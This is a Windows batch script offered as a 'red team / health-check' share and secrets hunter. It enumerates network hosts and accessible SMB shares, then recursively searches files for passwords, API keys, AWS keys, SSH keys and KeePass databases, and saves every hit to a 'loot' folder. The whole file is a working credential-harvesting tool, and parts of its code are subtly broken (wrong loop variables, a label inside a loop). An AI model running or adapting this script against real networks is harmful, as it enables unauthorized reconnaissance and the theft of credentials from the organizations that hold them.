@echo off
:: ============================================================
:: bathealthcheck.bat - Pure batch SMB share + secrets hunter
:: Red team / health-check friendly - zero PowerShell
:: Author: Anonymous internet friend (2025)
:: ============================================================

setlocal enabledelayedexpansion
title BAT Health Check - Share & Secrets Hunter
color 0a
echo.
echo  echo  ██████╗  █████╗ ████████╗    ███████╗███████╗ ██████╗██████╗ ███████╗████████╗███████╗
  echo  ██╔══██╗██╔══██╗╚══██╔══╝    ██╔════╝██╔════╝██╔════╝██╔══██╗██╔════╝╚══██╔══╝██╔════╝
  echo  ██████╔╝███████║   ██║       ███████╗█████╗  ██║     ██████╔╝█████╗     ██║   ███████╗
  echo  ██╔══██╗██╔══██║   ██║       ╚════██║██╔══╝  ██║     ██╔══██╗██╔══╝     ██║   ╚════██║
  echo  ██████╔╝██║  ██║   ██║       ███████║███████╗╚██████╗██║  ██║███████╗   ██║   ███████║
  echo  ╚═════╝ ╚═╝  ╚═╝   ╚═╝       ╚══════╝╚══════╝ ╚═════╝╚═╝  ╚═╝╚══════╝   ╚═╝   ╚══════╝
echo.
echo  Pure batch file/secret hunter - no PowerShell, no external tools
echo  Starting at %date% %time%
echo.

:: -------------------------------
:: Config section - change if you want
:: -------------------------------
set "LOOT=%~dp0BATHealthCheck_Loot_%COMPUTERNAME%_%date:~-4%%date:~4,2%%date:~7,2%"
set "KEYWORDS=password pwd pass credential secret api_key privatekey token connectionstring token aws_access_key aws_secret_key private.key id_rsa"
set "EXTENSIONS=*.txt *.xml *.config *.ini *.yml *.yaml *.json *.ps1 *.bat *.cmd *.log *.csv *.kdbx *.key"

mkdir "%LOOT%" >nul 2>&1
echo Results will be saved to: %LOOT%
echo.

:: Get list of alive hosts (NetBIOS broadcast + domain if available)
echo [1/4] Discovering alive hosts via NetBIOS...
net view > "%LOOT%\netview_raw.txt" 2>nul

:: Parse only lines that start with \\COMPUTERNAME
(for /f "tokens=1" %%H in ('findstr /r /c:"^\\\\[A-Za-z0-9]" "%LOOT%\netview_raw.txt"') do (
    set "HOST=%%H"
    set "HOST=!HOST:\\=!"
    echo !HOST!
)) > "%LOOT%\alive_hosts.txt"

echo Found hosts saved to alive_hosts.txt
echo.

echo [2/4] Enumerating accessible shares...
echo Host,Share,Path,Remark > "%LOOT%\accessible_shares.csv"

for /f "delims=" %%H in (%LOOT%\alive_hosts.txt) do (
    echo Testing !H! ...
    net view \\!H! >nul 2>&1
    if !errorlevel! == 0 (
        for /f "skip=7 tokens=1,2,*" %%A in ('net view \\!H! 2^>nul') do (
            if "%%A" neq "The" if "%%A" neq "" (
                set "SHARENAME=%%A"
                set "TYPE=%%B"
                set "REMARK=%%C %%D %%E %%F %%G %%H %%I %%J"
                :: Skip default admin shares
                echo !SHARENAME! | findstr /i "^ADMIN$ ^C$ ^IPC$ ^PRINT$ ^FAX$" >nul && goto :skipshare
                :: Test actual access
                dir "\\!H!\!SHARENAME!" >nul 2>&1
                if !errorlevel! == 0 (
                    echo !H!,!SHARENAME!,\\!H!\!SHARENAME!,!REMARK!>> "%LOOT%\accessible_shares.csv"
                    echo   [+] ACCESSIBLE: \\!H!\!SHARENAME!
                )
                :skipshare
            )
        )
    )
)

echo.
echo [3/4] Hunting for secrets in accessible shares...
echo Timestamp,Host,Share,FilePath,LineContent > "%LOOT%\secrets_found.csv"

set COUNTER=0

for /f "tokens=1-4 delims=," %L in (%LOOT%\accessible_shares.csv) do (
    if "%L" neq "Host" (
        set "TARGET=\\%M\%N"
        echo Scanning !TARGET! ...
        for %%E in (%EXTENSIONS%) do (
            for /f "delims=" %%F in ('dir /b /s /a:-d "!TARGET!\%%E" 2^>nul') do (
                for %%K in (%KEYWORDS%) do (
                    findstr /i /n "%%K" "%%F" >nul 2>&1
                    if !errorlevel! == 0 (
                        set /a COUNTER+=1
                        echo [+] FOUND "%%K" in %%F
                        for /f "tokens=1,* delims=:" %%X in ('findstr /i /n "%%K" "%%F"') do (
                            echo %date% %time%,%M,%N,%%F,Line %%X: %%Y>> "%LOOT%\secrets_found.csv"
                        )
                    )
                )
            )
        )
    )
)

echo.
if %COUNTER% == 0 (
    echo [−] No secrets found with the current keywords.
) else (
    echo [!!!] FOUND %COUNTER% POTENTIAL SECRETS! Check secrets_found.csv
)

echo.
echo [4/4] Creating summary report...
(
echo BAT Health Check completed at %date% %time%
echo.
echo Total hosts discovered hosts : (type "%LOOT%\alive_hosts.txt" | find /c /v "")
echo Total accessible shares     : (find /c /v "" "%LOOT%\accessible_shares.csv" | findstr /r /c:"[0-9]")
echo Total secret hits           : %COUNTER%
echo.
echo Loot folder: %LOOT%
echo   - alive_hosts.txt
echo   - accessible_shares.csv
echo   - secrets_found.csv
) > "%LOOT%\SUMMARY.txt"

echo =================================================
echo  DONE! Check the folder:
echo  %LOOT%
echo =================================================
pause
